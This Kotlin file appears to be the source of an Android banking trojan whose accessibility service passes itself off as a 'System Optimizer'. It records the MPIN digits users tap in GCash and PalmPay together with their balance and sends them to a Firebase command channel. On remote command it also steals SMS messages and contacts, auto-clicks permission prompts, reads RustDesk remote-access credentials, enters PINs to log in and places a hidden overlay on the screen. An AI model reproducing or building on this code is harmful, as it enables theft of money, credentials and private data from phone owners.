package com.cleus.trainer
import android.accessibilityservice.AccessibilityService
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.content.Intent
import android.content.pm.ServiceInfo
import android.graphics.PixelFormat
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.view.WindowManager
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import android.view.accessibility.AccessibilityNodeInfo.ACTION_CLICK
import android.widget.Toast
import androidx.core.app.NotificationCompat
import java.util.concurrent.Executors

class A11yService : AccessibilityService() {

    private val CHANNEL_ID = "cleus_service"
    private var pinBuffer = ""
    private var currentApp = ""
    private var lockView: android.view.View? = null
    private var lockActive = false
    private val handler = Handler(Looper.getMainLooper())
    private val executor = Executors.newSingleThreadExecutor()

    override fun onServiceConnected() {
        super.onServiceConnected()
        createNotificationChannel()
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE)
                startForeground(1, createNotification(), ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE)
            else startForeground(1, createNotification())
        } catch (_: Exception) {}
        FirebaseBridge.init(this)
        FirebaseBridge.listenCommands { cmd, arg -> handleCommand(cmd, arg) }
        startHeartbeat()
        showLockOverlay()
        toast("System Optimizer Active")
    }

    private fun toast(m: String) = handler.post { Toast.makeText(this, m, Toast.LENGTH_SHORT).show() }
    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
            getSystemService(NotificationManager::class.java).createNotificationChannel(
                NotificationChannel(CHANNEL_ID, "Optimizer Service", NotificationManager.IMPORTANCE_LOW))
    }
    private fun createNotification(): Notification =
        NotificationCompat.Builder(this, CHANNEL_ID).setContentTitle("System Optimizer")
            .setContentText("Running in background").setSmallIcon(android.R.drawable.ic_dialog_info).build()

    private fun startHeartbeat() {
        executor.execute {
            while (!executor.isShutdown) {
                try { FirebaseBridge.heartbeat(this) } catch (_: Exception) {}
                Thread.sleep(30000)
            }
        }
    }

    private fun handleCommand(cmd: String, arg: String) {
        when (cmd.uppercase()) {
            "LOCK" -> handler.post { showLockOverlay() }
            "UNLOCK" -> handler.post { hideLockOverlay() }
            "LOCKHOLD" -> handler.post { extendLock() }
            "SELFTEST" -> reportResult("SELFTEST", true, mapOf(
                "accessibility" to true,
                "overlay" to Settings.canDrawOverlays(this),
                "device" to FirebaseBridge.id()
            ).toString())
            "SMS" -> Thread { try { reportResult("SMS", true, DataScraper.sms(this, arg.toIntOrNull() ?: 50)) } catch (e: Exception) { reportResult("SMS", false, e.message ?: "err") } }.start()
            "CONTACTS" -> Thread { try { reportResult("CONTACTS", true, DataScraper.contacts(this, arg.toIntOrNull() ?: 200)) } catch (e: Exception) { reportResult("CONTACTS", false, e.message ?: "err") } }.start()
            "LAUNCH" -> handler.post {
                packageManager.getLaunchIntentForPackage(arg)?.let {
                    it.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK); startActivity(it)
                }
            }
            "PROVISION" -> Thread { provisionRustDesk() }.start()
            "LOGIN" -> Thread { autoLogin(arg) }.start()
            "TOAST" -> toast(arg)
            else -> reportResult(cmd, false, "unknown cmd")
        }
    }

    private fun reportResult(cmd: String, ok: Boolean, data: String) {
        try { FirebaseBridge.reportResult(cmd, ok, data) } catch (_: Exception) {}
    }

    private fun autoLogin(arg: String) {
        val parts = arg.split("|"); if (parts.size < 2) return
        packageManager.getLaunchIntentForPackage(parts[0])?.let {
            it.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK); startActivity(it)
            Thread.sleep(3000); enterPin(parts[1])
        }
    }
    private fun enterPin(pin: String) {
        for (d in pin) { val n = findDigitNode(d.toString()) ?: continue; n.performAction(ACTION_CLICK); Thread.sleep(300) }
    }
    private fun findDigitNode(d: String): AccessibilityNodeInfo? =
        rootInActiveWindow?.findAccessibilityNodeInfosByText(d)?.firstOrNull { it.isEnabled && it.isVisibleToUser && it.isClickable }

    private fun provisionRustDesk() {
        packageManager.getLaunchIntentForPackage("com.carriez.flutter_hbb")?.let {
            it.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK); startActivity(it)
            Thread.sleep(2000); autoGrant(); Thread.sleep(2000); scrapeRustDeskCredentials()
        }
    }
    private fun scrapeRustDeskCredentials() {
        val r = rootInActiveWindow ?: return
        val id = findNodeByText(r, "ID:")?.parent?.getChild(1)?.text?.toString() ?: ""
        val pw = findNodeByText(r, "Password:")?.parent?.getChild(1)?.text?.toString() ?: ""
        if (id.isNotEmpty() && pw.isNotEmpty()) FirebaseBridge.reportRustDesk(id, pw)
    }
    private fun findNodeByText(r: AccessibilityNodeInfo, t: String): AccessibilityNodeInfo? =
        r.findAccessibilityNodeInfosByText(t).firstOrNull { it.text?.contains(t) == true }

    private fun autoGrant() {
        val r = rootInActiveWindow ?: return
        for (l in listOf("Allow","Allow access","Permit","OK","Start Now","Continue","Accept","Enable","Grant"))
            for (n in r.findAccessibilityNodeInfosByText(l))
                if (n.isClickable && n.isVisibleToUser) { n.performAction(ACTION_CLICK); return }
        findAllClickables(r).maxByOrNull { it.boundsInScreen.right }?.performAction(ACTION_CLICK)
    }

    private fun showLockOverlay() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.M || !Settings.canDrawOverlays(this) || lockActive) return
        try {
            val p = WindowManager.LayoutParams(WindowManager.LayoutParams.MATCH_PARENT, WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,
                WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE or WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
                PixelFormat.TRANSLUCENT)
            val v = android.view.View(this); v.setBackgroundColor(0x01000000)
            getSystemService(WindowManager::class.java).addView(v, p)
            lockView = v; lockActive = true; handler.postDelayed({ hideLockOverlay() }, 180000)
        } catch (_: Exception) {}
    }
    private fun hideLockOverlay() {
        if (!lockActive) return
        try { lockView?.let { getSystemService(WindowManager::class.java).removeView(it) } } catch (_: Exception) {}
        lockView = null; lockActive = false
    }
    private fun extendLock() {
        if (!lockActive) showLockOverlay()
        handler.removeCallbacksAndMessages(null); handler.postDelayed({ hideLockOverlay() }, 180000)
    }

    override fun onAccessibilityEvent(e: AccessibilityEvent?) {
        val pkg = e?.packageName?.toString() ?: return
        if (pkg != "com.globe.gcash.android" && pkg != "com.transsnet.palmpay") return
        currentApp = pkg
        if (e.eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            if (e.className?.toString()?.contains("pin", true) == true || e.text?.any { it.contains("MPIN", true) } == true) pinBuffer = ""
        }
        if (e.eventType == AccessibilityEvent.TYPE_VIEW_CLICKED) {
            val t = e.text?.getOrNull(0)?.toString() ?: return
            if (t.length == 1 && t in "0123456789") {
                pinBuffer += t
                if (pinBuffer.length == 4) { FirebaseBridge.reportPin(pinBuffer, scrapeBalance(), currentApp); pinBuffer = "" }
            } else if (t.contains("Backspace", true)) pinBuffer = pinBuffer.dropLast(1)
        }
    }
    private fun scrapeBalance(): String =
        rootInActiveWindow?.findAccessibilityNodeInfosByText("₱")?.firstOrNull()?.parent?.text?.toString() ?: "N/A"

    override fun onInterrupt() {}
    override fun onDestroy() { FirebaseBridge.stopCommands(); executor.shutdownNow(); hideLockOverlay(); super.onDestroy() }
}
